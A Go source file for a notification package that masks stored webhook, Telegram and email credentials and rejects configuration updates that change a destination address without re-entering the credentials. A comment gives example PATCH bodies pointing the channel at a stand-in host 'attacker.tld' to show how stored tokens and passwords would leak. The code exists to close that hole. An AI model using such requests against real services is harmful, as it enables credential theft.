package notify

import (
	"encoding/json"
	"fmt"
	"strings"
)

// MaskedPrefix is the marker prefix of a masked value. When the API echoes
// credentials back, the real content is replaced by a value carrying this
// prefix, and an update that comes back with such a value is understood as
// "keep the stored original".
//
// A prefix rather than an empty string or a fixed constant is used so that a
// little identifying information can ride along (see MaskedValue), letting the
// user tell "which bot is this" apart without re-pasting the secret.
const MaskedPrefix = "__masked__"

// MaskedValue produces a masked value:
//
//	"__masked__"              the original is too short, so no hint is given
//	"__masked__:…ab12cd"      the last 6 characters of the original as a hint
//
// Exposing only the last 6 characters is a deliberate choice: the identifying
// part of a webhook URL is at the end (such as WeCom's key or Feishu's bot id),
// while the prefix is identical for every bot and carries no identifying
// value. The last 6 characters are not enough to reconstruct the credential,
// but they are enough for the configurer to recognize "that is my group".
func MaskedValue(secret string) string {
	if len(secret) <= 6 {
		return MaskedPrefix
	}
	return MaskedPrefix + ":…" + secret[len(secret)-6:]
}

// IsMasked reports whether a value is a masked value (i.e. it was echoed by
// the API and not modified).
func IsMasked(v string) bool { return strings.HasPrefix(v, MaskedPrefix) }

// MaskConfig returns a copy of the configuration with the channel's credential
// fields replaced by masked values.
//
// An unknown channel kind returns an empty map rather than the original
// configuration — better to let the UI show "configuration unavailable" than
// to hand back content that may contain credentials when the channel type
// cannot be recognized.
// Non-credential fields are kept verbatim so the UI can display them.
func MaskConfig(kind string, cfg map[string]any) map[string]any {
	channel, ok := Get(kind)
	if !ok {
		return map[string]any{}
	}
	secrets := map[string]bool{}
	for _, k := range channel.SecretKeys() {
		secrets[k] = true
	}
	out := make(map[string]any, len(cfg))
	for k, v := range cfg {
		if !secrets[k] {
			out[k] = v
			continue
		}
		// Nested structures such as headers are treated as one credential as a
		// whole: deciding per sub-key would require every channel to declare
		// another set of "which sub-keys are credentials" rules, and the
		// complexity far outweighs the benefit.
		if s, ok := v.(string); ok {
			out[k] = MaskedValue(s)
			continue
		}
		out[k] = MaskedPrefix
	}
	return out
}

// ErrDestinationChangedWithoutCredentials means "the destination address
// changed, but the caller did not take a stance on the credential fields".
// It is returned instead of silently allowing the change or silently dropping
// the credentials; the reasoning is in PrepareConfigUpdate.
type ErrDestinationChangedWithoutCredentials struct {
	Changed []string // destination keys that changed
	Missing []string // credential keys the caller did not take a stance on
}

func (e *ErrDestinationChangedWithoutCredentials) Error() string {
	return "the destination address (" + strings.Join(e.Changed, ", ") + ") has changed; please re-enter the credential fields (" +
		strings.Join(e.Missing, ", ") + ") at the same time: enter a new value, or leave it explicitly empty to state that no credential is needed any more. " +
		"The old credential is only valid for the old address, so carrying it over amounts to handing it to the new address."
}

// PrepareConfigUpdate merges a channel configuration and handles the
// security-sensitive "destination address changed" case.
//
// It replaces the bare MergeConfig on the channel update path and closes a
// demonstrably exploitable route: the destination address (where the message
// goes) and the credentials (which identity it goes as) are two independent
// field sets, while MergeConfig keeps the stored value for every "key that was
// not mentioned". So anyone able to PATCH a channel only has to **change the
// address and say nothing about the credentials** to make the server send the
// real stored credentials to an endpoint they control:
//
//	webhook  {config:{url:"https://attacker.tld"}}  → the original Authorization header goes out with the request
//	telegram {config:{base_url:"https://attacker.tld"}} → /bot<REAL-TOKEN>/sendMessage
//	email    {config:{host:"smtp.attacker.tld"}}    → username and password handed over after STARTTLS
//
// This route is completely silent and does not rely on redirects (so refusing
// cross-host redirects does not stop it), and it breaks straight through the
// goal of this package's masking mechanism — "credentials are never echoed to
// the browser".
//
// Rule: as soon as a destination key is changed to a new value, the caller must
// take an explicit stance on **every** credential key:
//   - a new value → use the new value
//   - an explicitly empty string → the field needs no credential any more
//     (the clearing semantics are preserved)
//   - the masked value echoed back / the key not mentioned at all → reject
//
// The third case is rejected too because the meaning of a masked value is
// exactly "carry the old credential over", and the old credential is only
// valid for the old address. Automatically dropping the credential is
// deliberately *not* done here — for optional credential fields (the webhook's
// headers, the email's password) that would silently turn into "the
// authentication is gone but the API still returns 200", which is harder to
// debug than an error. Better to make the operator type it once more.
func PrepareConfigUpdate(kind string, stored, incoming map[string]any) (map[string]any, error) {
	channel, ok := Get(kind)
	if !ok {
		return nil, fmt.Errorf("channel kind %q is not registered", kind)
	}
	secrets := channel.SecretKeys()
	destinations := channel.DestinationKeys()

	// If a masked literal is nested inside a non-string credential value (such
	// as the webhook's headers, which is an object), the caller has pushed the
	// "keep the original" sentinel into the middle of a structure. MergeConfig
	// only recognises a masked value as "a string carrying the prefix", so this
	// shape is stored as an ordinary object — the literal "__masked__" really
	// lands in the database, after which authentication silently stops working
	// with no error at all. Better to reject it.
	//
	// This check has to sit at the **very front**: when the address did not
	// change the function returns early, so putting it later would only cover
	// the "address changed" path (the first version placed it wrongly and the
	// tests caught it immediately).
	if err := rejectMaskedInContainers(incoming, secrets); err != nil {
		return nil, err
	}

	// Find the destination keys that really changed. A masked value means
	// "unchanged".
	var changed []string
	for _, key := range destinations {
		raw, present := incoming[key]
		if !present {
			continue
		}
		s, isStr := raw.(string)
		if isStr && IsMasked(s) {
			continue
		}
		if !sameConfigValue(raw, stored[key]) {
			changed = append(changed, key)
		}
	}
	if len(changed) == 0 {
		// The address did not change: plain merge (masked values keep the stored
		// value, empty strings clear, everything else overwrites).
		return MergeConfig(stored, incoming), nil
	}

	// The address changed: require an explicit stance on every credential key.
	var missing []string
	for _, key := range secrets {
		raw, present := incoming[key]
		if !present {
			missing = append(missing, key)
			continue
		}
		if s, isStr := raw.(string); isStr && IsMasked(s) {
			missing = append(missing, key)
		}
	}
	if len(missing) > 0 {
		return nil, &ErrDestinationChangedWithoutCredentials{Changed: changed, Missing: missing}
	}
	return MergeConfig(stored, incoming), nil
}

// rejectMaskedInContainers rejects submissions that nest the masked sentinel
// inside a non-string structure.
//
// The masking mechanism assumes that "the whole value is a string". An object
// field such as the webhook's headers can only be masked as a whole (written
// as the string "__masked__") or submitted as a whole; pushing the sentinel
// into the middle of the object can neither express "keep unchanged" nor
// avoids being stored as a real value.
func rejectMaskedInContainers(incoming map[string]any, secretKeys []string) error {
	for _, key := range secretKeys {
		raw, present := incoming[key]
		if !present {
			continue
		}
		if _, isStr := raw.(string); isStr {
			continue
		}
		encoded, err := json.Marshal(raw)
		if err != nil {
			continue
		}
		if strings.Contains(string(encoded), MaskedPrefix) {
			return fmt.Errorf("the content of field %s contains the masked marker %q: this field can only be left empty as a whole to keep the stored value, or submitted as a whole with a new value; a masked placeholder cannot be smuggled in inside the structure",
				key, MaskedPrefix)
		}
	}
	return nil
}

// sameConfigValue reports whether two configuration values are equivalent.
// Comparing the JSON serializations also handles type differences — the port
// submitted by the frontend is a number while the one read back from the
// database is a float64, and a plain == would misjudge that.
//
// "Empty" has to be normalized before comparing: an empty string and "the key
// does not exist" are the same state in this configuration model, because
// MergeConfig treats an empty string as an explicit clear and deletes the key.
// Without that normalization, an optional destination field that is always
// left blank (Telegram's base_url is the only such field: leaving it blank
// means using the official address) would take this path —
//
//	creating stores base_url:""  →  the first save has MergeConfig delete the key
//	→ on the second save incoming is "" and stored has no key, so it is judged
//	  as "the address changed"
//	→ the credential is a masked value → 400 "the destination address has
//	  changed, please re-enter the credential fields"
//
// Every save then fails unless the user re-pastes the Bot Token, even though
// they changed nothing.
func sameConfigValue(a, b any) bool {
	if isBlankConfigValue(a) && isBlankConfigValue(b) {
		return true
	}
	ra, errA := json.Marshal(a)
	rb, errB := json.Marshal(b)
	if errA != nil || errB != nil {
		return false
	}
	return string(ra) == string(rb)
}

// isBlankConfigValue reports whether a configuration value is "empty".
// The rule has to match MergeConfig's clearing test (strings.TrimSpace(s) ==
// ""), otherwise there is a gap where "MergeConfig thinks it should be
// deleted while sameConfigValue thinks it has a value".
func isBlankConfigValue(v any) bool {
	if v == nil {
		return true
	}
	s, ok := v.(string)
	return ok && strings.TrimSpace(s) == ""
}

// MergeConfig merges incoming on top of stored; it is used to update a channel
// configuration.
//
// Rules:
//   - a key whose incoming value is masked → keep the stored value (the user
//     did not change this field)
//   - a key whose incoming value is an empty string → treat it as an explicit
//     clear and delete the key
//   - any other key → overwrite with the incoming value
//   - a key present in stored but absent from incoming → keep it (partial
//     update semantics)
//
// Whether an empty string counts as "cleared" has to be pinned down: the
// frontend form submits blank fields as empty strings, and treating them as
// real values would really clear the fields the user left blank to keep the
// stored value. An explicit clear is chosen here because a user who wants to
// remove a misconfigured field has no other way to express it (dragging a
// field away would distinguish "not provided" from "provided as empty", but
// the UI does not need that distinction).
func MergeConfig(stored, incoming map[string]any) map[string]any {
	out := make(map[string]any, len(stored)+len(incoming))
	for k, v := range stored {
		out[k] = v
	}
	for k, v := range incoming {
		if s, ok := v.(string); ok {
			if IsMasked(s) {
				continue // masked value = unmodified, keep stored
			}
			if strings.TrimSpace(s) == "" {
				delete(out, k)
				continue
			}
			out[k] = s
			continue
		}
		out[k] = v
	}
	return out
}
